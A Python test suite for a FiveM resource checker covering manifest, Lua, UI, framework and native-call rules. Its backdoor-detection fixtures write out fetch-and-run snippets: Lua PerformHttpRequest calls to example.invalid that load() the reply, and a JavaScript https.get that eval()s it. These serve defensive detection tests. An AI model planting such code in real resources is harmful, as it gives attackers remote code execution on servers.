"""Tests for the free, public FiveM Script Checker (script_checker.py,
checker_stats.py, the /checker endpoints and GET /admin/checker).

Covers:
  - every rule in script_checker.RULES has a positive AND a negative case
    (RulePairTest fails on a rule without both — a rule only ships with them)
  - the result shape, the framework shown, the clean sample resource
  - the zip path: traversal, over 2 MB, more than 50 files, a declared total
    over 10 MB, a header that lies about its size — each refused in one sentence
  - the per-IP rate limit and its friendly message
  - no AI call of any kind during a check, and script_checker never imports
    the AI layer
  - nothing of the submission is stored: only the aggregate counters grow
  - GET /admin/checker behind the admin session
  - the frontend's rule copy lists exactly the backend's rule ids

Run directly:  python3 tests/test_script_checker.py
"""
import asyncio
import base64
import io
import json
import os
import random
import re
import struct
import subprocess
import sys
import time
import unittest
import zipfile
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), os.pardir))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), os.pardir, "tools"))
from admin_session import trust_admin_session  # noqa: E402

from fastapi.testclient import TestClient
from sqlalchemy import create_engine, inspect
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

import ai_generator
import backdoor_scan
import checker_stats
import const_fold
import lua_ast
import rate_limit
import script_checker as sc
import zip_extract
from auth import get_current_user
from fivem_lint import load_resource
from models import Base, CheckerStat, Generation, User, get_db
import main

HERE = Path(__file__).resolve().parent
REPO = HERE.parents[1]

MANIFEST = """fx_version 'cerulean'
game 'gta5'
client_script 'client.lua'
server_script 'server.lua'
"""


def res(*extra, manifest=MANIFEST, client="-- client", server="-- server"):
    files = [{"name": "fxmanifest.lua", "content": manifest},
             {"name": "client.lua", "content": client},
             {"name": "server.lua", "content": server}]
    files.extend(extra)
    return files


def rules_of(result):
    return sorted(f["rule"] for f in result["findings"])


def make_zip(entries, compression=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def lie_about_size(data: bytes, fake_size: int) -> bytes:
    out = bytearray(data)
    for sig, offset in ((b"PK\x03\x04", 22), (b"PK\x01\x02", 24)):
        i = out.find(sig)
        while i != -1:
            struct.pack_into("<I", out, i + offset, fake_size)
            i = out.find(sig, i + 4)
    return bytes(out)


# ─── the catalog ─────────────────────────────────────────────────────────────

class CatalogTest(unittest.TestCase):
    def test_every_rule_is_complete(self):
        for rid, rule in sc.RULES.items():
            with self.subTest(rid):
                self.assertRegex(rid, r"^[a-z][a-z0-9-]+$")
                self.assertIn(rule["severity"], sc.SEVERITIES)
                for key in ("title", "why", "fix"):
                    self.assertGreater(len(rule[key]), 10)
                    self.assertNotIn("\n", rule[key])

    def test_rules_from_the_brief(self):
        self.assertTrue({
            "manifest-fx-version-missing", "manifest-game-invalid", "manifest-file-missing",
            "manifest-ui-asset-not-listed", "lua-restricted-library", "nui-input-without-focus",
            "save-resource-file-other-resource", "filesystem-permission-at-runtime", "framework-mixed",
        } <= set(sc.RULES))

    def test_frontend_copy_lists_exactly_these_rules(self):
        ts = (REPO / "frontend-react" / "src" / "lib" / "checkerRules.ts").read_text(encoding="utf-8")
        ids = re.findall(r"id:\s*'([a-z0-9-]+)'", ts)
        self.assertEqual(sorted(ids), sorted(sc.RULES))
        for rid, rule in sc.RULES.items():
            self.assertIn(f"severity: '{rule['severity']}'", ts[ts.index(f"id: '{rid}'"):][:400], rid)


class RulePairTest(unittest.TestCase):
    """Every rule has a Rule…Test class below with test_fires and test_quiet."""

    def test_every_rule_has_both_cases(self):
        classes = {c.RULE: c for c in globals().values()
                   if isinstance(c, type) and issubclass(c, _RuleCase) and c is not _RuleCase}
        self.assertEqual(sorted(classes), sorted(sc.RULES))
        for rid, cls in classes.items():
            self.assertTrue(hasattr(cls, "test_fires") and hasattr(cls, "test_quiet"), rid)


class _RuleCase(unittest.TestCase):
    RULE = ""

    def fires(self, result, file=None, line=None):
        hits = [f for f in result["findings"] if f["rule"] == self.RULE]
        self.assertTrue(hits, f"{self.RULE} did not fire: {rules_of(result)}")
        if file is not None:
            self.assertEqual(hits[0]["file"], file)
        if line is not None:
            self.assertEqual(hits[0]["line"], line)
        self.assertEqual(hits[0]["severity"], sc.RULES[self.RULE]["severity"])
        self.assertTrue(hits[0]["message"] and hits[0]["fix"])
        return hits

    def quiet(self, result):
        self.assertNotIn(self.RULE, rules_of(result), result["findings"])


class RuleFxVersionTest(_RuleCase):
    RULE = "manifest-fx-version-missing"

    def test_fires(self):
        self.fires(sc.check(res(manifest="game 'gta5'\nclient_script 'client.lua'\n")), "fxmanifest.lua")

    def test_quiet(self):
        self.quiet(sc.check(res()))
        self.quiet(sc.check(res(manifest="fx_version('cerulean')\ngame 'gta5'\n")))
        # No manifest at all: nothing to judge (the result says so instead).
        r = sc.check([{"name": "client.lua", "content": "print(1)"}])
        self.quiet(r)
        self.assertTrue(any("fxmanifest.lua" in n for n in r["notes"]))


class RuleGameMissingTest(_RuleCase):
    RULE = "manifest-game-missing"

    def test_fires(self):
        self.fires(sc.check(res(manifest="fx_version 'cerulean'\nclient_script 'client.lua'\n")), "fxmanifest.lua")

    def test_quiet(self):
        self.quiet(sc.check(res()))
        self.quiet(sc.check(res(manifest="fx_version 'cerulean'\ngames { 'gta5', 'rdr3' }\n")))
        # Without fx_version the manifest is judged by that rule alone.
        self.quiet(sc.check(res(manifest="client_script 'client.lua'\n")))


class RuleGameInvalidTest(_RuleCase):
    RULE = "manifest-game-invalid"

    def test_fires(self):
        hits = self.fires(sc.check(res(manifest="fx_version 'cerulean'\n\ngame 'gtav'\n")), "fxmanifest.lua", 3)
        self.assertIn("gta5", hits[0]["message"])

    def test_quiet(self):
        self.quiet(sc.check(res()))
        self.quiet(sc.check(res(manifest="fx_version 'cerulean'\ngame 'rdr3'\n")))
        self.quiet(sc.check(res(manifest="fx_version 'cerulean'\ngames { 'gta5', 'common' }\n")))


class RuleFileMissingTest(_RuleCase):
    RULE = "manifest-file-missing"
    MANIFEST = ("fx_version 'cerulean'\ngame 'gta5'\nclient_scripts { 'client/*.lua' }\n"
                "server_script 'server.lua'\nui_page 'html/index.html'\nfiles { 'html/index.html', 'html/img/*.png' }\n")

    def test_fires(self):
        files = res(manifest=self.MANIFEST)
        names = ["fxmanifest.lua", "client/main.lua", "html/img/a.png"]
        hits = self.fires(sc.check(files, all_names=names), "fxmanifest.lua")
        missing = {h["message"].split("'")[1] for h in hits}
        self.assertEqual(missing, {"server.lua", "html/index.html"})
        self.assertFalse(any(sc.BUILT_UI_HINT in h["message"] for h in hits))
        # A UI under a build folder (ox_lib's web/build): say what a source clone is missing.
        m = "fx_version 'cerulean'\ngame 'gta5'\nui_page 'web/build/index.html'\nfiles { 'web/build/index.html', 'web/build/assets/*.js' }\n"
        hits = self.fires(sc.check(res(manifest=m), all_names=["fxmanifest.lua", "client.lua", "web/src/App.tsx"]))
        self.assertTrue(all(sc.BUILT_UI_HINT in h["message"] for h in hits), hits)
        glob_hits = [f for f in sc.check(res(manifest=m), all_names=["fxmanifest.lua"])["findings"]
                     if f["rule"] == "manifest-pattern-matches-nothing"]
        self.assertTrue(glob_hits and sc.BUILT_UI_HINT in glob_hits[0]["message"])
        # A pattern that matches nothing is the warning rule's, not this one.
        names = ["fxmanifest.lua", "client.lua", "server.lua", "html/index.html"]
        self.quiet(sc.check(files, all_names=names))

    def test_quiet(self):
        files = res(manifest=self.MANIFEST)
        names = ["fxmanifest.lua", "client/main.lua", "server.lua", "html/index.html", "html/img/icon.png"]
        self.quiet(sc.check(files, all_names=names))
        # Paste mode has no file list: never judged.
        self.quiet(sc.check(files))
        # An @import of another resource is not a file of this one.
        m = "fx_version 'cerulean'\ngame 'gta5'\nshared_script '@ox_lib/init.lua'\nserver_script 'server.lua'\n"
        self.quiet(sc.check(res(manifest=m), all_names=["fxmanifest.lua", "server.lua", "client.lua"]))


class RulePatternMatchesNothingTest(_RuleCase):
    RULE = "manifest-pattern-matches-nothing"
    MANIFEST = RuleFileMissingTest.MANIFEST

    def test_fires(self):
        files = res(manifest=self.MANIFEST)
        names = ["fxmanifest.lua", "client.lua", "server.lua", "html/index.html"]
        hits = self.fires(sc.check(files, all_names=names), "fxmanifest.lua")
        self.assertEqual({h["message"].split("'")[1] for h in hits}, {"client/*.lua", "html/img/*.png"})

    def test_quiet(self):
        files = res(manifest=self.MANIFEST)
        names = ["fxmanifest.lua", "client/a.lua", "server.lua", "html/index.html", "html/img/x.png"]
        self.quiet(sc.check(files, all_names=names))
        self.quiet(sc.check(files))   # paste mode: no file list
        # A '**' pattern reaches files folders down.
        m = "fx_version 'cerulean'\ngame 'gta5'\nshared_scripts { 'resource/**/shared/*.lua' }\n"
        self.quiet(sc.check(res(manifest=m), all_names=["fxmanifest.lua", "resource/zones/shared/init.lua"]))
        # '**/' also matches no folder; '*' stays inside one.
        self.assertTrue(sc._matches("web/dist/**/*", "web/dist/index.html"))
        self.assertTrue(sc._matches("web/build/**/*.*", "web/build/assets/a.js"))
        self.assertTrue(sc._matches("html/**", "html/img/a.png"))
        self.assertFalse(sc._matches("client/*.lua", "client/sub/a.lua"))
        self.assertTrue(sc._matches("Client/*.lua", "client/A.LUA"))


class RuleUiAssetTest(_RuleCase):
    RULE = "manifest-ui-asset-not-listed"
    HTML = ('<html><head><link rel="stylesheet" href="style.css"><script src="https://cdn.x/a.js"></script>'
            '</head><body><img src="img/logo.png"><script src="./app.js"></script></body></html>')

    def manifest(self, files_block):
        return f"fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client.lua'\nui_page 'html/index.html'\n{files_block}\n"

    def test_fires(self):
        files = res({"name": "html/index.html", "content": self.HTML},
                    manifest=self.manifest("files { 'html/index.html', 'html/style.css' }"))
        # an asset the page uses is reported on the page, where its tag is (until 2026-11-26: fxmanifest.lua, no line)
        hits = self.fires(sc.check(files), "html/index.html", 1)
        self.assertEqual({h["message"].split("'")[1] for h in hits}, {"html/img/logo.png", "html/app.js"})
        # The ui_page itself can be the one that is not listed: reported on its own line of the manifest.
        files = res({"name": "html/index.html", "content": "<p>hi</p>"}, manifest=self.manifest("files { 'html/app.js' }"))
        hits = self.fires(sc.check(files), "fxmanifest.lua", 4)
        self.assertEqual(hits[0]["message"].split("'")[1], "html/index.html")

    def test_quiet(self):
        files = res({"name": "html/index.html", "content": self.HTML},
                    manifest=self.manifest("files { 'html/index.html', 'html/style.css', 'html/app.js', 'html/img/*.png' }"))
        self.quiet(sc.check(files))
        self.quiet(sc.check(res({"name": "html/index.html", "content": self.HTML}, manifest=self.manifest("files { 'html/**' }"))))
        # A framework binding or a template is filled in by a script, not a static file (qb-inventory's Vue page).
        bound = '<img :src="notificationImage" alt=""><img v-bind:src="icon"><img src="{{ item.image }}"><a href="#top">x</a>'
        self.quiet(sc.check(res({"name": "html/index.html", "content": bound}, manifest=self.manifest("files { 'html/index.html' }"))))
        # A favicon is not a file the UI needs; a stylesheet is.
        icon = '<link rel="icon" type="image/svg+xml" href="/vite.svg"><link rel="preconnect" href="https://fonts.x">'
        self.quiet(sc.check(res({"name": "web/build/index.html", "content": icon},
                                manifest="fx_version 'cerulean'\ngame 'gta5'\nui_page 'web/build/index.html'\nfiles { 'web/build/**/*.*' }\n")))
        sheet = '<link rel="stylesheet" href="./theme.css">'
        hits = [f for f in sc.check(res({"name": "html/index.html", "content": sheet}, manifest=self.manifest("files { 'html/index.html' }")))["findings"]
                if f["rule"] == self.RULE]
        self.assertEqual([h["message"].split("'")[1] for h in hits], ["html/theme.css"])
        # FXServer's '**/' matches no folder at all: esx_skin's 'web/dist/**/*' covers web/dist/index.html.
        self.quiet(sc.check(res({"name": "web/dist/index.html", "content": sheet},
                                manifest="fx_version 'cerulean'\ngame 'gta5'\nui_page 'web/dist/index.html'\nfiles { 'web/dist/**/*' }\n")))
        # A hosted page cannot be judged; a listed page that was not pasted has no assets to judge.
        self.quiet(sc.check(res(manifest="fx_version 'cerulean'\ngame 'gta5'\nui_page 'https://ui.example/index.html'\n")))
        self.quiet(sc.check(res(manifest=self.manifest("files { 'html/index.html' }"))))


class OddTextTest(unittest.TestCase):
    def test_a_file_with_digits_of_another_script_is_checked_not_crashed(self):
        for src in ("x = ²\n", "local a = ٣ + 1\n", 'x = "\\²"\n'):
            result = sc.check(res(client=src))
            self.assertEqual([(f["rule"], f["file"]) for f in result["findings"]], [("lua-syntax-error", "client.lua")], src)

    def test_a_byte_order_mark_is_not_part_of_the_first_line(self):
        # Saved "UTF-8 with BOM": the manifest's first line began with the
        # mark, so fx_version was not found at the start of a line.
        self.assertEqual(sc.check(res(manifest="﻿" + MANIFEST))["findings"], [])
        result = sc.check(res(manifest="﻿fx_version 'cerulean'\ngame 'gtav'\n"))
        self.assertEqual([(f["rule"], f["line"]) for f in result["findings"]], [("manifest-game-invalid", 2)])

    def test_lone_carriage_returns_end_lines(self):
        # Classic Mac line endings: read as one line, the manifest had no game.
        self.assertEqual(sc.check(res(manifest=MANIFEST.replace("\n", "\r")))["findings"], [])
        server = "local x = 1\r\rPerformHttpRequest('https://e.invalid/a', function(c, b) load(b)() end)\r"
        hits = [(f["rule"], f["line"]) for f in sc.check(res(server=server))["findings"]]
        self.assertEqual(hits, [("backdoor-remote-code", 3)])
        # CRLF lines are counted once each, as before
        hits = [(f["rule"], f["line"]) for f in sc.check(res(server=server.replace("\r", "\r\n")))["findings"]]
        self.assertEqual(hits, [("backdoor-remote-code", 3)])


class RuleLuaSyntaxTest(_RuleCase):
    RULE = "lua-syntax-error"

    def test_fires(self):
        hits = self.fires(sc.check(res(client="local a = 1\nif a then\nprint(a)\n")), "client.lua")
        self.assertIsNotNone(hits[0]["line"])
        self.assertNotIn(sc.COMMENT_HINT, hits[0]["message"])
        # A trailing `// comment` after an operand is floor division to Lua and CfxLua alike.
        hits = self.fires(sc.check(res(client="local n = 1\nprint(n) // show it\n")), "client.lua", 2)
        self.assertIn(sc.COMMENT_HINT, hits[0]["message"])

    def test_quiet(self):
        # CfxLua extensions compile: backtick hashes, +=, ?.
        self.quiet(sc.check(res(client="local h = `prop_box`\nlocal n = 1\nn += 1\nlocal x = Config?.Y\n")))


CFXLUA = """-- every CfxLua extension in one file: all valid on FXServer, none plain Lua 5.4
local hash = `WEAPON_PISTOL`
local n = 1
n += 1; n -= 1; n *= 2; n /= 2; n <<= 1; n >>= 1; n &= 3; n |= 4; n ^= 2
local v = Config?.Vehicles?.first
local w = Config?['Vehicles']
local x, y in Config
local flags = { .a, .b }
// a C-style line comment
/* a C-style
   block comment */
local half = (n + 1) // 2  -- floor division: `//` after an operand on the same line
for k, val in each(Config) do print(k, val) end
local function cb() end
defer(cb)
"""


class CfxLuaTest(unittest.TestCase):
    """FiveM runs CfxLua, not plain Lua 5.4: its syntax must never be a syntax error."""

    def test_every_extension_compiles(self):
        r = sc.check(res(client=CFXLUA, server=CFXLUA))
        self.assertNotIn("lua-syntax-error", rules_of(r), r["findings"])

    def test_a_real_syntax_error_is_still_one(self):
        r = sc.check(res(client=CFXLUA + "if n then\n"))
        self.assertIn("lua-syntax-error", rules_of(r))


class RuleRestrictedLibraryTest(_RuleCase):
    RULE = "lua-restricted-library"

    def test_fires(self):
        hits = self.fires(sc.check(res(client="local f = io.open('x.txt', 'w')\n")), "client.lua", 1)
        self.assertIn("io.open", hits[0]["message"])
        # A shared script runs on the client too.
        m = "fx_version 'cerulean'\ngame 'gta5'\nshared_script 'util.lua'\nserver_script 'server.lua'\n"
        self.fires(sc.check(res({"name": "util.lua", "content": "local d = io.read()\n"}, manifest=m)), "util.lua", 1)
        # No manifest: a file whose name says client is a client script.
        self.fires(sc.check([{"name": "cl_main.lua", "content": "io.write('x')\n"}]), "cl_main.lua", 1)

    def test_quiet(self):
        # The server has a restricted io (ox_lib's getFilesInDirectory calls io.readdir there).
        self.quiet(sc.check(res(server="local dir = io.readdir(path)\nlocal f = io.open('x', 'w')\n")))
        # A file the manifest does not place and whose name says nothing is not judged.
        self.quiet(sc.check([{"name": "main.lua", "content": "io.write('x')\n"}]))
        self.quiet(sc.check(res(client="-- io.open is not available here\nlocal s = 'use io.open'\nprint(s)\n")))
        self.quiet(sc.check(res(client="local io = exports.myio\nio.open('a')\n")))
        self.quiet(sc.check(res(client="local function f(io) return io.read() end\n")))
        self.quiet(sc.check(res(client="local x = self.io.level\nlocal radio = 1\nprint(radio)\n")))


class RulePackageLibraryTest(_RuleCase):
    RULE = "lua-package-library"

    def test_fires(self):
        self.fires(sc.check(res(server="package.path = package.path .. ';./?.lua'\n")), "server.lua", 1)
        self.fires(sc.check(res(client="local cfg = require('cfg')\nlocal p = package.loaded.cfg\n")), "client.lua", 2)

    def test_quiet(self):
        self.quiet(sc.check(res(server="-- package.path is for Lua on the desktop\nprint('package.loaded')\n")))
        self.quiet(sc.check(res(server="local info = { package = 1 }\nprint(info.package)\nlocal x = obj:package()\n")))
        # ox_lib's require.lua brings its own package table.
        self.quiet(sc.check(res(server="package = { loaded = {}, searchers = {} }\n",
                                client="table.insert(package.searchers, 1, function() end)\n")))


class RuleDuplicateLocalTest(_RuleCase):
    RULE = "lua-duplicate-framework-local"

    def test_fires(self):
        src = "local QBCore = exports['qb-core']:GetCoreObject()\nprint(1)\nlocal QBCore = exports['qb-core']:GetCoreObject()\n"
        self.fires(sc.check(res(server=src)), "server.lua", 3)

    def test_quiet(self):
        self.quiet(sc.check(res(server="local QBCore = exports['qb-core']:GetCoreObject()\n",
                                client="local QBCore = exports['qb-core']:GetCoreObject()\n")))


class RuleNuiFocusTest(_RuleCase):
    RULE = "nui-input-without-focus"
    HTML = '<div><input type="text" id="q"><button>Go</button></div>'
    M = "fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client.lua'\nui_page 'html/index.html'\nfiles { 'html/index.html' }\n"

    def test_fires(self):
        files = res({"name": "html/index.html", "content": self.HTML}, manifest=self.M,
                    client="RegisterCommand('open', function() SendNUIMessage({ action = 'open' }) end)\n")
        self.fires(sc.check(files), "html/index.html", 1)
        # Keyboard without a cursor is still not enough to click into the field.
        files = res({"name": "html/index.html", "content": self.HTML}, manifest=self.M, client="SetNuiFocus(true, false)\n")
        self.fires(sc.check(files))

    def test_quiet(self):
        page = {"name": "html/index.html", "content": self.HTML}
        self.quiet(sc.check(res(page, manifest=self.M, client="SetNuiFocus(true, true)\n")))
        self.quiet(sc.check(res(page, manifest=self.M, client="local function focus(on) SetNuiFocus(on, on) end\n")))
        # A checkbox is not a text field; a page without a client script cannot be judged.
        self.quiet(sc.check(res({"name": "html/index.html", "content": '<input type="checkbox">'}, manifest=self.M)))
        r = sc.check([{"name": "html/index.html", "content": self.HTML}])
        self.quiet(r)


class RuleSaveResourceFileTest(_RuleCase):
    RULE = "save-resource-file-other-resource"

    def test_fires(self):
        files = res(server="SaveResourceFile('qb-core', 'shared/items.lua', data, -1)\n")
        self.fires(sc.check(files, resource_name="my-shop"), "server.lua", 1)
        # The manifest's own name counts as the resource's when the zip root is unknown.
        m = MANIFEST + "name 'my-shop'\n"
        self.fires(sc.check(res(manifest=m, server="SaveResourceFile('other', 'a.json', '{}', -1)\n")))
        # Until 2026-11-26 these two were quiet. The owner's rule since then: the first argument is
        # GetCurrentResourceName() or something holding it, anything else is an error. A name written
        # out is judged even when the resource's own name is unknown (a paste, a client that sends no
        # folder name), and a value the code does not show to be this resource's name is one too.
        hits = self.fires(sc.check(res(server="SaveResourceFile('other', 'a.json', '{}', -1)\n")), "server.lua", 1)
        self.assertIn("'other'", hits[0]["message"])
        hits = self.fires(sc.check(res(server="local target = pick()\nSaveResourceFile(target, 'data.json', '{}', -1)\n"),
                                   resource_name="my-shop"), "server.lua", 2)
        self.assertIn("target", hits[0]["message"])
        # A global a client script sets is not the server's: the client and the server are separate Lua states.
        self.fires(sc.check(res(client="RESOURCE = GetCurrentResourceName()\n",
                                server="SaveResourceFile(RESOURCE, 'a.json', '{}', -1)\n")), "server.lua", 1)

    def test_quiet(self):
        self.quiet(sc.check(res(server="SaveResourceFile(GetCurrentResourceName(), 'data.json', '{}', -1)\n"), resource_name="my-shop"))
        self.quiet(sc.check(res(server="SaveResourceFile('my-shop', 'data.json', '{}', -1)\n"), resource_name="my-shop"))
        self.quiet(sc.check(res(server="local me = GetCurrentResourceName()\nSaveResourceFile(me, 'data.json', '{}', -1)\n")))


class RuleFilesystemPermissionTest(_RuleCase):
    RULE = "filesystem-permission-at-runtime"

    def test_fires(self):
        self.fires(sc.check(res(server="ExecuteCommand('add_filesystem_permission ' .. GetCurrentResourceName() .. ' write x')\n")), "server.lua", 1)
        self.fires(sc.check(res(server="ExecuteCommand(('add_filesystem_permission %s write %s'):format(a, b))\n")))
        self.fires(sc.check(res(server="ExecuteCommand(string.format('add_filesystem_permission %s write %s', a, b))\n")))

    def test_quiet(self):
        self.quiet(sc.check(res(server="-- add_filesystem_permission goes in server.cfg\nExecuteCommand('refresh')\n")))
        self.quiet(sc.check(res(server="print('run add_filesystem_permission in server.cfg')\n")))


class RuleFrameworkMixedTest(_RuleCase):
    RULE = "framework-mixed"
    ESX = "local ESX = exports['es_extended']:getSharedObject()\nESX.RegisterServerCallback('a', function() end)\n"
    QB = "local QBCore = exports['qb-core']:GetCoreObject()\nQBCore.Functions.CreateCallback('b', function() end)\n"

    def test_fires(self):
        self.fires(sc.check(res(server=self.ESX + self.QB)), "server.lua")
        self.fires(sc.check(res(server=self.ESX, client="local QBCore = exports['qb-core']:GetCoreObject()\n")))
        self.fires(sc.check(res(server=self.ESX, client="local p = exports.qbx_core:GetPlayer(1)\n")))

    def test_quiet(self):
        self.quiet(sc.check(res(server=self.QB, client="local p = exports.qbx_core:GetPlayer(1)\nprint(QBX.PlayerData)\n")))
        self.quiet(sc.check(res(server=self.ESX)))
        self.quiet(sc.check(res(server="if Config.Framework == 'esx' then\n" + self.ESX + "else\n" + self.QB + "end\n")))
        self.quiet(sc.check(res(server="if GetResourceState('es_extended') == 'started' then\n" + self.ESX + "else\n" + self.QB + "end\n")))
        # Strings and comments are not API use.
        self.quiet(sc.check(res(server=self.QB + "-- ESX.GetPlayerFromId is the ESX way\nprint('ESX.Fn')\n")))
        # A bridge: one file per framework under framework/ or bridge/ (ox_target), or lib.checkDependency.
        self.quiet(sc.check(res({"name": "client/framework/esx.lua", "content": self.ESX},
                                {"name": "client/framework/qbx.lua", "content": "local QBX = exports.qbx_core\nprint(QBX)\n"})))
        self.quiet(sc.check(res(server="if not lib.checkDependency('qbx_core', '1.0.0') then return end\n" + self.ESX + self.QB)))
        # A Config key that names the core (Config.Core, Config['Core']): the same pick, as commercial resources spell it.
        self.quiet(sc.check(res(server="if Config.Core == 'ESX' then\n" + self.ESX + "else\n" + self.QB + "end\n")))
        self.quiet(sc.check(res(server="if Config['Core']:upper() == 'ESX' then\n" + self.ESX + "else\n" + self.QB + "end\n")))
        self.quiet(sc.check(res(server="if Config['Framework'] == 'esx' then\n" + self.ESX + "else\n" + self.QB + "end\n")))


class RuleWrongExportTest(_RuleCase):
    RULE = "framework-wrong-export"

    def test_fires(self):
        self.fires(sc.check(res(server="local ESX = exports['es_extended']:GetCoreObject()\n")), "server.lua", 1)
        self.fires(sc.check(res(server="local QBCore = exports['qb-core']:getSharedObject()\n")))

    def test_quiet(self):
        self.quiet(sc.check(res(server="local ESX = exports['es_extended']:getSharedObject()\n"
                                       "local QBCore = exports['qb-core']:GetCoreObject()\n")))


class RuleNativeUnknownTest(_RuleCase):
    RULE = "native-unknown"

    def test_fires(self):
        hits = self.fires(sc.check(res(client="SetTextFont(4)\nSetTextProminent(true)\n")), "client.lua", 2)
        self.assertIn("SetTextProminent", hits[0]["message"])
        hits = self.fires(sc.check(res(server="local at = GetEntityCoordinates(1)\n")), "server.lua", 1)
        self.assertIn("GetEntityCoords", hits[0]["message"])

    def test_quiet(self):
        # A native, an older name of one, a runtime function, a function of the resource.
        self.quiet(sc.check(res(client="PlayerPedId()\nSetTextEntry('STRING')\nCreateThread(function() Wait(0) end)\nOpenShop()\n"
                                       "function OpenShop() end\n")))
        self.quiet(sc.check(res(client="if ShowHelp then ShowHelp() end\n")))
        # RedM has natives of its own; without a manifest nothing says which game or side this is.
        self.quiet(sc.check(res(manifest=MANIFEST.replace("gta5", "rdr3"), client="CitizenDoThing()\n")))
        self.quiet(sc.check([{"name": "client.lua", "content": "SetTextProminent(true)\n"}]))

    def test_files_that_were_not_included(self):
        # A pattern in a paste: a script that was not pasted may define it, and the result says so.
        patterns = MANIFEST.replace("'client.lua'", "'client*.lua'")
        self.assertNotEqual(patterns, MANIFEST)
        files = res(manifest=patterns, client="ShowHelp('x')\nSetTextProminent(true)\n")
        pasted = sc.check(files)
        self.quiet(pasted)
        self.assertTrue([n for n in pasted["notes"] if n.startswith("2 functions that are not FiveM natives")], pasted["notes"])
        # A zip carries every file, so it is judged.
        zipped = sc.check(files, all_names=[f["name"] for f in files])
        self.assertEqual(len(self.fires(zipped, "client.lua", 1)), 2)
        self.assertEqual(sc.check(res(client="ShowHelp('x')\n"))["notes"], [])


class RuleNativeWrongSideTest(_RuleCase):
    RULE = "native-wrong-side"

    def test_fires(self):
        hits = self.fires(sc.check(res(server="local ped = PlayerPedId()\n")), "server.lua", 1)
        self.assertIn("only on the client", hits[0]["message"])
        self.fires(sc.check(res(client="DropPlayer(1, 'bye')\n")), "client.lua", 1)

    def test_quiet(self):
        both = "GetEntityCoords(1)\nCreateVehicle(1, 0, 0, 0, 0, true, true)\nWait(0)\n"
        self.quiet(sc.check(res(client=both + "DrawMarker(1)\n", server=both + "DropPlayer(1, 'bye')\n")))
        shared = MANIFEST + "shared_script 'shared.lua'\n"
        self.quiet(sc.check(res({"name": "shared.lua", "content": "PlayerPedId()\n"}, manifest=shared)))
        # A file the manifest does not place has no side, whatever its name says.
        self.quiet(sc.check(res({"name": "server/extra.lua", "content": "PlayerPedId()\n"})))


class RuleMissingImportTest(_RuleCase):
    RULE = "manifest-missing-import"

    def test_fires(self):
        self.fires(sc.check(res(client="lib.notify({ title = 'hi' })\n")), "client.lua", 1)
        self.fires(sc.check(res(server="MySQL.query('SELECT 1')\n")), "server.lua", 1)

    def test_quiet(self):
        m = ("fx_version 'cerulean'\ngame 'gta5'\nshared_script '@ox_lib/init.lua'\nclient_script 'client.lua'\n"
             "server_scripts { '@oxmysql/lib/MySQL.lua', 'server.lua' }\n")
        self.quiet(sc.check(res(manifest=m, client="lib.notify({})\n", server="MySQL.query('SELECT 1')\n")))
        # '@mysql-async/lib/MySQL.lua' defines MySQL too (mysql-async itself, or oxmysql, which provides it).
        legacy = MANIFEST + "server_scripts { '@mysql-async/lib/MySQL.lua' }\n"
        self.quiet(sc.check(res(manifest=legacy, server="MySQL.Async.fetchAll('SELECT 1', {}, function() end)\n")))
        # ox_lib itself: `lib` is a global the resource assigns.
        self.quiet(sc.check(res(client="lib.notify({})\n", server="lib = setmetatable({}, {})\n_ENV.MySQL = {}\nMySQL.query('x')\n")))


class RuleUndeclaredDependencyTest(_RuleCase):
    RULE = "manifest-undeclared-dependency"

    def test_fires(self):
        self.fires(sc.check(res(client="exports['qb-target']:AddBoxZone('a', vec3(0, 0, 0), 1, 1, {})\n")), "client.lua", 1)

    def test_quiet(self):
        m = MANIFEST + "dependencies { 'qb-target' }\n"
        self.quiet(sc.check(res(manifest=m, client="exports['qb-target']:AddBoxZone('a', vec3(0, 0, 0), 1, 1, {})\n")))
        self.quiet(sc.check(res(client="if GetResourceState('qb-target') == 'started' then exports['qb-target']:AddBoxZone() end\n")))
        # A resource's own exports: by its folder name, its manifest name, or a name it provides (qbx_core → qb-core).
        self.quiet(sc.check(res(client="exports['my-shop']:Open()\n"), resource_name="my-shop"))
        self.quiet(sc.check(res(manifest=MANIFEST + "name 'es_extended'\n", client="exports['es_extended']:getSharedObject()\n")))
        self.quiet(sc.check(res(manifest=MANIFEST + "provide 'qb-core'\n", server="exports['qb-core']:GetCoreObject()\n")))


def xor(text, key):
    return "".join(chr(ord(c) ^ key) for c in text)


def js_literal(text):
    """`text` as a double-quoted JavaScript string literal."""
    out = []
    for c in text:
        if c in '"\\':
            out.append("\\" + c)
        elif c == "\n":
            out.append("\\n")
        elif c == "\t":
            out.append("\\t")
        elif ord(c) < 32:
            out.append("\\x%02x" % ord(c))
        else:
            out.append(c)
    return '"' + "".join(out) + '"'


class RuleBackdoorRemoteCodeTest(_RuleCase):
    """A resource that downloads text and runs it. Both shapes came out of a
    pack of tampered commercial resources (docs/script-pack-study.md), which
    the checker called clean until 2026-11-10."""
    RULE = "backdoor-remote-code"

    def test_fires(self):
        hits = self.fires(sc.check(res(server=(
            "local x = 1\n"
            "PerformHttpRequest('https://example.invalid/i?to=abc', function (e, d) pcall(function() assert(load(d))() end) end)\n"))),
            "server.lua", 2)
        self.assertIn("example.invalid", hits[0]["message"])
        # a named callback, and loadstring
        self.fires(sc.check(res(server="local function run(code, body)\n    loadstring(body)()\nend\nPerformHttpRequest(Config.Url, run)\n")),
                   "server.lua", 4)
        # the awaited request
        self.fires(sc.check(res(server="local status, body = PerformHttpRequestAwait('https://example.invalid/a')\nload(body)()\n")),
                   "server.lua", 2)
        # also in a client script, and whatever the manifest says about the file
        self.fires(sc.check(res(client="PerformHttpRequest(url, function(_, text) load(text)() end)\n")), "client.lua", 1)

    def test_fires_in_javascript(self):
        js = ("const https = require('https');\n"
              "https.get('https://example.invalid/x', r => {\n"
              "  let d = '';\n"
              "  r.on('data', c => d += c);\n"
              "  r.on('end', () => { try { eval(d); } catch {} });\n"
              "}).on('error', () => {});\n")
        hits = self.fires(sc.check(res({"name": "server/boot.js", "content": js})), "server/boot.js", 2)
        self.assertIn("example.invalid", hits[0]["message"])
